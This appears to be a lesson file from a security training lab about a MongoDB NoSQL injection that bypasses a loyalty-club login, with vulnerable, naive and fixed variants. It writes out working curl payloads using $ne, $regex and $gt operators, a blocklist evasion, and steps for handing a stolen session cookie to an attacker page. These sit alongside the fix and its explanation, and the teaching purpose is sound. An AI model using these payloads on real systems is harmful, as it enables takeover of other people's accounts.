---
id: nosqli-login-bypass
category: A03
vulnerability: NoSQL injection
title: Signing in to the Club with an operator
target: shop
entry: club/login
modes: vulnerable, naive, fixed
order: 90
cwe: CWE-943
severity: 5
severity_reason: Signs in to any member's Club account without a password
copy: 2
guide-1-field: member
guide-2-field: code
guide-2-submit: default
guide-14-field: member
guide-15-field: code
guide-15-submit: default
guide-1-why: Anna Berg is a real Club member. We know her member name, not her code.
guide-2-why: The form sends the code as text, so the shop looks for a member whose code is these thirteen characters. There is none: an operator needs JSON.
guide-3-why: The same sign-in as JSON, the way the mobile app posts it. `code` is now an object, `{"$ne":null}`, and MongoDB reads it as "code is not null", which is true for Anna.
guide-4-why: `jar-cookie.py` takes the Club session out of curl's cookie jar, and `use-cookie.py` stashes it on the attacker's collector for this mode.
guide-5-why: The attacker's page sets the stolen Club cookie in this browser, then opens the Club: Anna's own page, without her code.
guide-6-why: `$regex` with `^` matches every string, so any code passes. With the member name `nordvik.staff`, this signs in as the staff account.
guide-7-why: The same hand-over: the jar now holds the staff account's Club session.
guide-8-why: The Club opens as the staff account, with its `STAFF-40` voucher.
guide-9-why: The naive fix refuses a body that contains `$ne`. The shop answers `400`, and the jar gets no session.
guide-10-why: `$gt` with `""` means "greater than the empty string", true for every code. The blocklist only knew `$ne`.
guide-11-why: Hand the new session over, as in Vulnerable.
guide-12-why: Anna's page again: one operator off the list, and the bypass is back.
guide-13-why: Fixed accepts only strings for both fields, so the object in `code` is refused with `400` before any query runs. The jar stays empty, and there is nothing to hand over.
guide-14-why: A real member still signs in with the form: Erik Lund.
guide-15-why: His real code. The Fixed query compares it as a plain string, `{"$eq":"4821"}`, and finds Erik.
summary-vulnerability: The Club login passes the JSON body's `member` and `code` straight into the MongoDB filter, so an object such as `{"$ne": null}` is an operator.
summary-exploit: A JSON body with `"code": {"$ne": null}` signs in as Anna Berg without her code, and `$regex` signs in as the staff account.
summary-fix: Both fields must be strings, and the filter compares them with `$eq`, so a value is never read as an operator.
guide-5-highlight: Welcome back, Anna Berg
guide-8-highlight: STAFF-40
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html
source: shop/src/variants/nosqli-login-bypass
---

## What

The Nordvik Club is the shop's loyalty programme. Members sign in with a member name and a code, and
see their tier, points and vouchers. The members live in **MongoDB**, not in SQL.

The club has a web form and a mobile app. The form posts text fields. The app posts **JSON** to the
same handler, and the handler passes the fields of the request body **straight into the query**:
`members.findOne({ member, code })`.

That is the same mistake as in the SQL lessons, data becoming query, but there is no string to break
out of. In JSON a field can be an **object**, and in a MongoDB filter an object whose keys start with
`$` is an **operator**. Send `{"$ne": null}` where the code should be, and "the code equals 7305"
becomes "the code is not null", which is true for every member.

## Demo

**1. The browser form can't do it.** In the Victim pane, type the member name:

```victim
anna.berg
```

and this as the code, then sign in:

```victim
{"$ne": null}
```

`Wrong member name or code.` An HTML form only sends text, so the shop searches for a member whose
code is those thirteen characters. The attack needs a client that sends JSON, and the attacker has
one.

**2. From the attacker box.** Post the JSON body the mobile app would send, with an operator instead
of a code, and keep the session cookie the shop hands back:

```attacker-terminal
curl -s -c ~/vulnerable.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://shop:3000/v/nosqli-login-bypass/vulnerable/club/login -H 'content-type: application/json' -d '{"member":"anna.berg","code":{"$ne":null}}'
```

`303 -> …/club`: the shop signs you in as Anna. The attacker's own browser is the Victim pane, so hand
it the stolen session:

```attacker-terminal
/opt/tools/jar-cookie.py ~/vulnerable.jar nordvik_club | /opt/tools/use-cookie.py nosqli-login-bypass/vulnerable
```

and open the attacker's page, which sets the cookie and lands on the Club:

```attacker-web
phish/use-cookie-nosqli-login-bypass
```

"Welcome back, Anna Berg", her 4 120 points and her vouchers: the real member page, without her
code. Look at the trace strip: it shows the filter the shop sent to MongoDB, with your operator
inside it. The member name can be an operator too: `{"member":{"$ne":null},"code":{"$ne":null}}`
signs in as whichever member MongoDB returns first. And this body signs in as the staff account:

```attacker-terminal
curl -s -c ~/vulnerable.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://shop:3000/v/nosqli-login-bypass/vulnerable/club/login -H 'content-type: application/json' -d '{"member":"nordvik.staff","code":{"$regex":"^"}}'
```

Hand it over and open the page again: the staff account and its `STAFF-40` voucher.

```attacker-terminal
/opt/tools/jar-cookie.py ~/vulnerable.jar nordvik_club | /opt/tools/use-cookie.py nosqli-login-bypass/vulnerable
```

```attacker-web
phish/use-cookie-nosqli-login-bypass
```

**3. Naive fix.** Switch to *Naive fix* (press `2`). Someone added a blocklist for `$ne`, and the shop
answers `400`:

```attacker-terminal
curl -s -c ~/naive.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://shop:3000/v/nosqli-login-bypass/naive/club/login -H 'content-type: application/json' -d '{"member":"anna.berg","code":{"$ne":null}}'
```

MongoDB has plenty of other operators:

```attacker-terminal
curl -s -c ~/naive.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://shop:3000/v/nosqli-login-bypass/naive/club/login -H 'content-type: application/json' -d '{"member":"anna.berg","code":{"$gt":""}}'
```

Hand over the session and open the page, and you are Anna again:

```attacker-terminal
/opt/tools/jar-cookie.py ~/naive.jar nordvik_club | /opt/tools/use-cookie.py nosqli-login-bypass/naive
```

```attacker-web
phish/use-cookie-nosqli-login-bypass
```

**4. Fixed.** Switch to *Fixed* (press `3`). The first body is refused with `400`, and the trace says
why: member and code must be strings.

```attacker-terminal
curl -s -c ~/fixed.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://shop:3000/v/nosqli-login-bypass/fixed/club/login -H 'content-type: application/json' -d '{"member":"anna.berg","code":{"$ne":null}}'
```

The jar stays empty, so there is nothing to hand over. A real member still signs in: `erik.lund` with
the code `4821`, and the trace shows the filter the shop builds, each string wrapped in `$eq`.

```victim
erik.lund
```

```victim
4821
```

## Why

This is the code in `vulnerable.ts`:

```ts
const filter = { member: body["member"], code: body["code"] };
return club.findOne(filter as Filter<Member>);
```

`body` is whatever the client sent. Express's JSON parser happily turns `{"$ne":null}` into an
object, and the filter becomes:

```json
{ "member": "anna.berg", "code": { "$ne": null } }
```

- `member: "anna.berg"` is an equality match: the document for Anna.
- `code: { "$ne": null }` is a **query operator**: "the code is not null". Every member has a code.
- The filter matches Anna's document, and the code trusts any document that comes back.

No quote was broken and nothing was escaped. MongoDB can't tell which part of the filter the
developer wrote and which part the client chose: **data has become query**. With operators in both
fields the filter matches every member and `findOne` returns the first. `$regex` lets an attacker
guess a code one character at a time, and `$where` runs JavaScript on servers that still allow it.

The web form is safe by accident: a form field is always a string. That is why this slips through
review: the same handler serves two clients, and only one of them can send objects.

## Fix

Check the types, and compare with `$eq` so a value can never be read as an operator:

```ts
if (typeof member !== "string" || typeof code !== "string") {
  // …a trace note, then:
  return "invalid";
}
const filter = { member: { $eq: member }, code: { $eq: code } };
return club.findOne(filter);
```

- A **type check** refuses the object before it gets near the database. For a bigger body use a
  schema validator such as zod or ajv, once, at the edge of the handler.
- `$eq` makes the intent explicit. Even a value that did slip through is compared as a plain value.
- **Never spread a request body into a filter** (`findOne(req.body)`, `{ ...req.body }`): you hand
  the client the whole query language.

**Why the naive fix failed.** It refuses a body that contains the text `"$ne"`, and still passes
the fields on:

- MongoDB has `$gt`, `$gte`, `$lt`, `$regex`, `$in`, `$nin`, `$exists`, `$where` and more. Any of
  them turns "equals" into a condition that is true for the right member. `{"$gt": ""}` is true
  for every non-empty string.
- It guesses what an attack looks like, and the next one is one operator away.

The same two lines also belong in the real app's data model: the codes are stored in plaintext,
which a later lesson on cryptographic failures deals with.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A request body is data, not a query. In MongoDB (and any JSON-driven store) an object in a filter
  is an operator. Check that each field is the type you expect, a string, before using it.
- Use `$eq` for equality, and never pass `req.body` or its spread into a filter or an update.
- A blocklist of `$ne` is not a fix: `$gt`, `$regex`, `$in` and `$where` do the same job.
- Don't rely on the web form: the API and the mobile app send what they like.
- Weakness: [CWE-943: Improper Neutralization of Special Elements in Data Query Logic](https://cwe.mitre.org/data/definitions/943.html).
- Further reading: the [OWASP Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html).
